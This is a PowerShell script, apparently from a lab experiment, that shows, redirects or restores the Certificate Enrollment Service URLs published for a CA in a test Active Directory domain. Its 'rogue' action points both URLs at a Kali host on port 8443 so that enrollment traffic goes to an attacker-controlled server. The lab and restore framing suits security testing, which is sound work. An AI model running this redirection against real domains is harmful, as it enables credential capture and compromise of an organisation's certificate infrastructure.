<#
h15-40-ces-url.ps1
Read or rewrite msPKI-Enrollment-Servers on the CA's pKIEnrollmentService object.
  -Action show
  -Action rogue     both entries point at kali01:8443
  -Action restore   the two original ca01.lab.local URLs
Sets the attribute through ADSI as the domain Administrator (the default
writers are DA, EA and the CA's own machine account).
#>
param([ValidateSet('show','rogue','restore')][string]$Action='show')
$ErrorActionPreference='Stop'
$cfg = 'CN=Configuration,DC=lab,DC=local'
$dn = "CN=LAB-CA01-CA,CN=Enrollment Services,CN=Public Key Services,CN=Services,$cfg"
$orig = @(
  "1`n4`n0`nhttps://ca01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES`n0",
  "1`n2`n0`nhttps://ca01.lab.local/LAB-CA01-CA_CES_Kerberos/service.svc/CES`n0"
)
$rogue = @(
  "1`n4`n0`nhttps://kali01.lab.local:8443/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES`n0",
  "1`n2`n0`nhttps://kali01.lab.local:8443/LAB-CA01-CA_CES_Kerberos/service.svc/CES`n0"
)
function Show($label) {
  $o = [ADSI]"LDAP://10.0.0.10/$dn"; $o.GetInfo()
  Write-Host "--- $label ---"
  $i = 0
  foreach ($v in $o.Properties['msPKI-Enrollment-Servers'].Value) { Write-Host ("[{0}] {1}" -f $i,($v -replace "`n",'\n')); $i++ }
}
Show 'before'
if ($Action -ne 'show') {
  $vals = if ($Action -eq 'rogue') { $rogue } else { $orig }
  $o = [ADSI]"LDAP://10.0.0.10/$dn"; $o.GetInfo()
  $o.Properties['msPKI-Enrollment-Servers'].Value = $vals
  $o.SetInfo()
  Write-Host "WROTE $Action"
  Show 'after'
}
& certutil -config 'CA01.lab.local\LAB-CA01-CA' -enrollmentServerUrl 2>&1 | Select-Object -Last 12
Write-Host "RESULT: H15_CES_URL_OK $Action"
